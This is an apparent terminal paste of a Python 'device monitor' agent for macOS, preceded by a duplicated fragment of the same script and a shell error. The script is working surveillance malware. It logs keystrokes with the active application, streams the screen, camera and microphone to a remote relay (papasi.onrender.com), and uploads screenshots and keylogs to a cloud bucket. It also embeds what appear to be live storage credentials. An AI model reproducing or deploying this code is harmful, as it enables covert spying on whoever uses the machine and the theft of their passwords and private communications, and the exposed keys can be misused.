state["screen"] = state["cam"] = state["mic"] = False
                    tasks = [
                        asyncio.create_task(stream_screen(ws)),
                        asyncio.create_task(stream_camera(ws)),
                        asyncio.create_task(stream_microphone(ws, loop)),
                        asyncio.create_task(stream_keystrokes(ws, loop)),
                    ]
                    try:
                        async for msg in ws:
                            if isinstance(msg, str):
                                await handle_command(json.loads(msg), ws)
                    finally:
                        for t in tasks:
                            t.cancel()
            except Exception as e:
                print("Reconnecting in 3s...", e)
                await asyncio.sleep(3)
    finally:
        sync_task.cancel()


if __name__ == "__main__":
    asyncio.run(main())
zsh: parse error near `}'
import asyncio
import io
import json
import subprocess
import time
import urllib.request
from pathlib import Path
import boto3
from botocore.config import Config
import cv2
import mss
import numpy as np
import sounddevice as sd
import websockets
from PIL import Image
from pynput import keyboard

# --- FILL IN YOUR VALUES ---
RENDER_DOMAIN = "papasi.onrender.com"  # No https:// prefix
MONITOR_TOKEN = "papasito@123python ~/device-monitor/mac_agent.py"
NTFY_TOPIC = "your-private-ntfy-topic"
B2_KEY_ID = "00519f0c5da1fc20000000001"
B2_APP_KEY = "K005Bzs/GH4y/Tj0F/aOhJxMjjZB09c"

B2_ENDPOINT = "https://s3.us-east-005.backblazeb2.com"
B2_BUCKET = "leno-vault-8841"
B2_REGION = "us-east-005"
SERVER_WS_URL = f"wss://{RENDER_DOMAIN}/ws/agent?token={MONITOR_TOKEN}"

QUEUE_DIR = Path.home() / "device-monitor" / "queue"
QUEUE_DIR.mkdir(parents=True, exist_ok=True)

s3 = boto3.client(
    "s3",
    endpoint_url=B2_ENDPOINT,
    aws_access_key_id=B2_KEY_ID,
    aws_secret_access_key=B2_APP_KEY,
    config=Config(signature_version="s3v4"),
    region_name=B2_REGION,
)

state = {"screen": False, "cam": False, "mic": False}
key_buffer: list[dict] = []


def send_ntfy_alert(message: str):
    try:
        req = urllib.request.Request(
            f"https://ntfy.sh/{NTFY_TOPIC}",
            data=message.encode("utf-8"),
            headers={"Title": "Device Active Alert", "Priority": "high"},
            method="POST",
        )
        urllib.request.urlopen(req, timeout=5)
    except Exception as e:
        print("ntfy error:", e)


def get_mac_front_app() -> str:
    try:
        out = subprocess.check_output(
            ["osascript", "-e", 'tell application "System Events" to get name of first application process whose frontmost is true'],
            stderr=subprocess.DEVNULL,
            timeout=1,
        )
        return out.decode("utf-8").strip() or "macOS"
    except Exception:
        return "macOS"


def queue_snap_now():
    with mss.mss() as sct:
        raw = sct.grab(sct.monitors[1])
        img = Image.frombytes("RGB", raw.size, raw.bgra, "raw", "BGRX")
        buf = io.BytesIO()
        img.save(buf, format="JPEG", quality=75)
        fname = f"snaps__{time.strftime('%Y-%m-%d')}__{time.strftime('%H-%M-%S')}.jpg"
        (QUEUE_DIR / fname).write_bytes(buf.getvalue())


def flush_cloud_queue():
    if key_buffer:
        batch = key_buffer[:]
        key_buffer.clear()
        fname = f"logs__{time.strftime('%Y-%m-%d')}__{time.strftime('%H-%M-%S')}.json"
        (QUEUE_DIR / fname).write_text(json.dumps(batch, indent=2), encoding="utf-8")

    for fpath in sorted(QUEUE_DIR.iterdir()):
        if not fpath.is_file():
            continue
        remote_key = fpath.name.replace("__", "/")
        try:
            ctype = "image/jpeg" if fpath.suffix == ".jpg" else "application/json"
            s3.upload_file(str(fpath), B2_BUCKET, remote_key, ExtraArgs={"ContentType": ctype})
            fpath.unlink()
            print("Uploaded & wiped local:", remote_key)
        except Exception as e:
            print("Upload retry later:", e)
            break


async def handle_command(cmd: dict, ws):
    action = cmd.get("action")
    if action == "toggle":
        target = cmd.get("target")
        if target in state:
            state[target] = bool(cmd.get("value"))
            print(f"Toggle {target} -> {state[target]}")
    elif action == "vault_snap":
        await asyncio.to_thread(queue_snap_now)
        await asyncio.to_thread(flush_cloud_queue)
        await ws.send(json.dumps({"type": "info", "text": "Snapshot uploaded to Backblaze B2!"}))
    elif action == "lock":
        subprocess.run(["pmset", "displaysleepnow"])


async def stream_screen(ws):
    with mss.mss() as sct:
        monitor = sct.monitors[1]
        while True:
            if state["screen"]:
                raw = sct.grab(monitor)
                img = Image.frombytes("RGB", raw.size, raw.bgra, "raw", "BGRX")
                img.thumbnail((1280, 720))
                buf = io.BytesIO()
                img.save(buf, format="JPEG", quality=55)
                await ws.send(b"\x01" + buf.getvalue())
                await asyncio.sleep(0.18)
            else:
                await asyncio.sleep(0.3)


async def stream_camera(ws):
    cap = None
    try:
        while True:
            if state["cam"]:
                if cap is None:
                    cap = cv2.VideoCapture(0)
                ret, frame = cap.read()
                if ret:
                    frame = cv2.resize(frame, (640, 360))
                    ok, enc = cv2.imencode(".jpg", frame, [int(cv2.IMWRITE_JPEG_QUALITY), 60])
                    if ok:
                        await ws.send(b"\x02" + enc.tobytes())
                await asyncio.sleep(0.15)
            else:
                if cap is not None:
                    cap.release()
                    cap = None
                await asyncio.sleep(0.3)
    finally:
        if cap is not None:
            cap.release()


async def stream_microphone(ws, loop):
    audio_q = asyncio.Queue(maxsize=30)
    stream = None

    def audio_callback(indata, frames, time_info, status):
        if state["mic"]:
            pcm_bytes = indata.copy().tobytes()
            loop.call_soon_threadsafe(
                lambda: audio_q.put_nowait(pcm_bytes) if not audio_q.full() else None
            )

    try:
        while True:
            if state["mic"]:
                if stream is None:
                    stream = sd.InputStream(
                        samplerate=16000, channels=1, dtype="int16", blocksize=2048, callback=audio_callback
                    )
                    stream.start()
                chunk = await audio_q.get()
                await ws.send(b"\x03" + chunk)
            else:
                if stream is not None:
                    stream.stop()
                    stream.close()
                    stream = None
                await asyncio.sleep(0.3)
    finally:
        if stream is not None:
            stream.stop()
            stream.close()


async def stream_keystrokes(ws, loop):
    key_q = asyncio.Queue()
    last_window = ""
    last_win_check = 0.0

    def on_press(key):
        try:
            k = key.char if key.char is not None else f"[{key.name}]"
        except AttributeError:
            k = f"[{key}]"
        loop.call_soon_threadsafe(key_q.put_nowait, k)

    listener = keyboard.Listener(on_press=on_press)
    listener.start()
    try:
        while True:
            k = await key_q.get()
            now = time.time()
            if now - last_win_check > 1.5:
                last_win_check = now
                win = await asyncio.to_thread(get_mac_front_app)
            else:
                win = last_window

            key_buffer.append({"t": time.strftime("%H:%M:%S"), "app": win, "key": k})
            payload = {"type": "key", "key": k}
            if win != last_window:
                last_window = win
                payload["window"] = win
            await ws.send(json.dumps(payload))
    finally:
        listener.stop()


async def cloud_sync_loop():
    while True:
        await asyncio.sleep(60)
        await asyncio.to_thread(flush_cloud_queue)


async def main():
    send_ntfy_alert(f"MacBook test agent online at {time.strftime('%I:%M %p')}")
    loop = asyncio.get_running_loop()
    sync_task = asyncio.create_task(cloud_sync_loop())
    try:
        while True:
            try:
                print("Connecting to Render relay...")
                async with websockets.connect(SERVER_WS_URL, max_size=2**22) as ws:
                    print("Connected! Open your Render URL on your Oppo phone.")
                    state["screen"] = state["cam"] = state["mic"] = False
                    tasks = [
                        asyncio.create_task(stream_screen(ws)),
                        asyncio.create_task(stream_camera(ws)),
                        asyncio.create_task(stream_microphone(ws, loop)),
                        asyncio.create_task(stream_keystrokes(ws, loop)),
                    ]
                    try:
                        async for msg in ws:
                            if isinstance(msg, str):
                                await handle_command(json.loads(msg), ws)
                    finally:
                        for t in tasks:
                            t.cancel()
            except Exception as e:
                print("Reconnecting in 3s...", e)
                await asyncio.sleep(3)
    finally:
        sync_task.cancel()


if __name__ == "__main__":
    asyncio.run(main())
(venv) sanudaku@SANUs-MacBook-Air device-monitor %
